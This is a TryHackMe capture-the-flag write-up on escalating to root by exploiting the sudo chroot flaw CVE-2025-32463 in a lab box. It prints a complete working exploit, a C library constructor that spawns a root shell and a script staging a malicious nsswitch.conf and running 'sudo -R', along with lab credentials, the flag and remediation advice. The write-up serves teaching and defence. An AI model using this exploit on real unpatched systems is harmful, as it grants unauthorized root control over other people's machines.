# TryHackMe — Advent of Cyber (Day 21): Top of the Stairs (Linux Privilege Escalation & CVE-2025-32463)

> [!NOTE]
> **Key Takeaway**
>
> Escalated vertically from the low-privileged `bandit-hunter` account (`uid=1001`) to `root` (`uid=0`) on `techo-relay` (`10.144.185.3`) by following a disciplined **Enumerate → Understand → Exploit → Verify** workflow. Version enumeration exposed **`sudo 1.9.15p5`** (vulnerable to **CVE-2025-32463**, fixed in **`1.9.17p1`**). Despite `sudo -l` confirming `bandit-hunter` had zero sudoers permissions, `sudo`'s `--chroot` (`-R`) flag resolved a user-controlled fake root containing a malicious `nsswitch.conf` *before* checking the sudoers policy—loading a rogue shared object constructor as `root` and spawning a privileged shell to capture `/root/flag.txt`.

---

## Scenario Overview

After Echo reveals that the earlier intrusions were part of a forgotten authorized pen test, Techo goes rogue and reclaims `root` on `techo-relay` (`10.144.185.3`)—a grid relay box that was never decommissioned. Playing as McSkidy alongside Echo, we start with a low-privileged SSH foothold and must perform **vertical privilege escalation** to regain `root` and stop a second blackout.

```mermaid
flowchart LR
    A["1. SSH Foothold<br/>bandit-hunter@10.144.185.3"] --> B["2. Enumerate<br/>id / sudo --version / sudo -l"]
    B --> C["3. Confirm Weakness<br/>sudo 1.9.15p5 (CVE-2025-32463)"]
    C --> D["4. Stage Fake Chroot<br/>woot/etc/nsswitch.conf + libnss_/woot1337.so.2"]
    D --> E["5. Trigger Exploit<br/>sudo -R woot woot"]
    E --> F["6. Verify & Capture<br/>id (uid=0) + cat /root/flag.txt"]
```

### Target Details

| Field | Value |
|---|---|
| **Target IP** | `10.144.185.3` |
| **Hostname / Role** | `techo-relay` (`AOC_Day21_2026_v4`) |
| **Initial Account** | `bandit-hunter` / `CatchMeIfYouCan` |
| **Vulnerability** | **CVE-2025-32463** (`sudo` `--chroot` / `-R` path resolution before sudoers check) |
| **Vulnerable Version** | `sudo 1.9.15p5` (affected: `1.9.14` – `1.9.17`) |
| **Patched Version** | `sudo 1.9.17p1` |
| **CVSS Score** | `9.3` (Critical, CNA) / `7.8` (High, NVD — local access required) |

---

## Step 1 — Initial Access & Targeted Enumeration

Connect over SSH using the provided low-privileged credentials:

```bash
ssh bandit-hunter@10.144.185.3
```

Before running any exploit, gather baseline facts about our identity, the installed `sudo` build, and our sudoers permissions.

### 1.1 Check Current Identity (`id`)

```bash
id
```

![aoc-day21-id-initial](../assets/aoc-day21-id-initial.png)

Output confirms we are an ordinary, unprivileged user with no `sudo` group membership:

```text
uid=1001(bandit-hunter) gid=1001(bandit-hunter) groups=1001(bandit-hunter)
```

### 1.2 Check the `sudo` Version (`sudo --version`)

```bash
sudo --version
```

![aoc-day21-sudo-version](../assets/aoc-day21-sudo-version.png)

The installed build is **`Sudo version 1.9.15p5`**, squarely inside the **CVE-2025-32463** vulnerable range (`1.9.14` through `1.9.17`).

### 1.3 Check Allowed `sudo` Commands (`sudo -l`)

```bash
sudo -l
```

![aoc-day21-sudo-list](../assets/aoc-day21-sudo-list.png)

```text
Sorry, user bandit-hunter may not run sudo on techo-relay.
```

Under normal circumstances, a refusal from `sudo -l` rules out sudoers misconfiguration abuse. Here, it is a critical signal: **CVE-2025-32463 requires no sudoers entry at all.**

### 1.4 Verify the `-R` / `--chroot` Option (`sudo --help`)

```bash
sudo --help
```

![aoc-day21-sudo-help](../assets/aoc-day21-sudo-help.png)

In the options list, `-R` maps directly to `--chroot=directory`:

```text
-R, --chroot=directory    change the root directory before running command
```

> [!NOTE]
> **CLI Quick Check (Small Slip & Lesson)**
>
> During enumeration, a malformed short flag (`sudo -hhelp`) was tried first and failed with exit code `1` before retrying with the long-form `sudo --help`. On GNU/Unix tools, single-dash options (`-h`) take single-letter flags or flag arguments, whereas long-form names require a double dash (`--help`).

---

## Step 2 — Understanding CVE-2025-32463 & Reviewing the Exploit

`sudo` is a **SUID-root** binary (`-rwsr-xr-x`, owned by `root`). In vulnerable versions (`1.9.14`–`1.9.17`), `sudo` has an ordering flaw: when invoked with `-R <dir>` (`--chroot`), it resolves paths inside the attacker-controlled fake root **before** evaluating the sudoers policy to check whether the user is even authorized to run `sudo`.

By placing a rogue `etc/nsswitch.conf` inside that fake root, `sudo` is tricked into loading an attacker-supplied NSS shared library (`libnss_*.so.2`) while still executing with **UID 0**.

> [!NOTE]
> **Try It Yourself — Lowercase `s` vs Capital `S` in SUID**
>
> In `-rwsr-xr-x`, lowercase **`s`** means the SUID bit is set **and** the owner execute bit (`x`) is enabled. A capital **`S`** means the SUID bit is set **without** execute permission, so the program cannot actually be executed as configured.

Before running anything, inspect both files staged in `~` (`nano library.c` and `nano exploit.sh`).

### 2.1 `library.c` — Rogue Shared Object Constructor

![aoc-day21-library-c](../assets/aoc-day21-library-c.png)

```c
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor)) void woot(void) {
    setreuid(0,0);
    setregid(0,0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", NULL);
}
```

- `__attribute__((constructor))` ensures `woot()` runs **automatically the moment the library is loaded**—before `sudo` reaches any policy denial.
- `setreuid(0,0)` and `setregid(0,0)` lock both real and effective UID/GID to `root` (`0`).
- `chdir("/")` moves out of the staging directory back to the real root, and `execl("/bin/bash", "/bin/bash", NULL)` replaces the process with a root shell.

### 2.2 `exploit.sh` — Staging Driver

![aoc-day21-exploit-sh](../assets/aoc-day21-exploit-sh.png)

```bash
#!/bin/bash
SRC_DIR=$(dirname "$(readlink -f "$0")")
STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)
cd "$STAGE" || exit 1
mkdir -p woot/etc libnss_
cp /etc/group woot/etc/group
echo "passwd: /woot1337" > woot/etc/nsswitch.conf
gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 "$SRC_DIR/library.c"
sudo -R woot woot
```

| Line | Purpose |
|---|---|
| `STAGE=$(mktemp -d /tmp/sudowoot.XXXXXX)` | Creates an isolated scratch directory under `/tmp` |
| `mkdir -p woot/etc libnss_` | Builds the fake chroot tree (`woot/etc`) and NSS library folder (`libnss_`) |
| `cp /etc/group woot/etc/group` | Copies group mappings so NSS group lookups stay valid |
| `echo "passwd: /woot1337" > woot/etc/nsswitch.conf` | Directs `passwd` lookups inside the fake root to the attacker's shared object |
| `gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 ...` | Compiles `library.c` as position-independent shared library with `woot` as initializer |
| `sudo -R woot woot` | Triggers `sudo --chroot woot`, causing NSS resolution to load `libnss_/woot1337.so.2` as `root` |

---

## Step 3 — Running the Exploit, Verifying Root & Capturing the Flag

Execute the staged exploit from the home directory:

```bash
cd ~
./exploit.sh
```

![aoc-day21-exploit-run](../assets/aoc-day21-exploit-run.png)

The prompt immediately switches from `$` (`bandit-hunter`) to `#` (`root@techo-relay:/#`).

### 3.1 Confirm `UID 0` Before Reading Protected Files

Never trust a prompt string alone—re-run `id` to confirm effective privilege:

```bash
id
```

![aoc-day21-id-root](../assets/aoc-day21-id-root.png)

```text
uid=0(root) gid=0(root) groups=0(root),1001(bandit-hunter)
```

### 3.2 Read `/root/flag.txt`

```bash
cat /root/flag.txt
```

![aoc-day21-root-flag](../assets/aoc-day21-root-flag.png)

<details>
<summary><strong>Root Flag (`/root/flag.txt`)</strong></summary>

<details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{Priv_escing_to_the_grid}</code></details>

</details>

---

## Session Review & Methodology Assessment

### What Went Well
- **Targeted enumeration before exploitation:** Checked identity (`id`), confirmed the `sudo` version (`1.9.15p5`) fell inside the CVE-2025-32463 range, and verified with `sudo -l` that the account had no sudoers privileges before touching the exploit—avoiding blind attempts.
- **Disciplined verification chain:** Ran `exploit.sh` to spawn the root shell, explicitly confirmed `UID 0` with `id`, and only then read `/root/flag.txt`, completing the privilege escalation chain cleanly.

### Flow Recap
- **Enumeration:** `id` → `sudo --version` → `sudo -l`
- **Flag Slip:** Typed `sudo -hhelp` instead of `sudo --help` → exit code `1` → retried with `--help`
- **Exploitation & Verification:** `./exploit.sh` → `id` (`uid=0(root)`) → `cat /root/flag.txt`

### Follow-Up Hands-On Challenge
- **Reproduce the exploit steps manually:** Instead of relying on `exploit.sh`, manually create the temporary fake chroot directory (`woot/etc`, `libnss_`), copy `/etc/group`, write the malicious `nsswitch.conf`, compile `library.c` into `libnss_/woot1337.so.2` with `gcc`, and invoke `sudo -R woot woot` to internalize every piece of the mechanism.

---

## Remediation & Defense

1. **Patch `sudo` immediately:** Upgrade to **`sudo 1.9.17p1`** or later to eliminate CVE-2025-32463 (which closes the `--chroot` ordering bug).
2. **Apply least privilege:** Minimize local account access, restrict unnecessary SUID binaries, and audit `/etc/sudoers` and group memberships regularly.
3. **Decommission stale hosts:** Remember the scenario root cause—`techo-relay` was left online after an earlier incident instead of being hardened or retired.

---

## Summary of Answers

| Task / Question | Answer |
|---|---|
| All-powerful Linux account with UID 0 | `root` |
| Command abused by Baron Samedit (CVE-2021-3156) | `sudo` |
| SUID runs with privileges of the file's ___ | `owner` |
| Moving straight up from ordinary user to admin | `vertical` |
| Installed `sudo` version on `techo-relay` | `1.9.15p5` |
| `sudo` option abused by CVE-2025-32463 | `--chroot` |
| Malicious config filename placed in fake root | `nsswitch.conf` |
| `sudo` release that fixed CVE-2025-32463 | `1.9.17p1` |
| Root flag (`/root/flag.txt`) | <details><summary>[ REDACTED // Reveal flag ]</summary><code>THM{Priv_escing_to_the_grid}</code></details> |

---

## Recommended Rooms for Further Knowledge

- **[Linux Privilege Escalation](https://tryhackme.com/room/linprivesc)** *(Recommended by this room)* — Hands-on practice across core Linux privilege escalation vectors (sudo, SUID, cron, capabilities, PATH hijacking, and NFS).
- **[Linux Privilege Escalation: Enumeration](https://tryhackme.com/room/linprivenum)** *(Recommended by this room)* — Structured host enumeration techniques to locate and validate privilege escalation paths before exploiting them.
- **Linux PrivEsc Arena** (`lpeworkshop` / TCM) — 16 classic vertical escalation techniques in a single lab environment (kernel, sudo, `LD_PRELOAD`, SUID, cron wildcards, and NFS `no_root_squash`).
- **Baron Samedit (CVE-2021-3156)** & **PwnKit (CVE-2021-4034)** — Deep-dive companion rooms exploring the other two landmark flaws in trusted, default SUID-root Linux binaries (`sudo` and `pkexec`).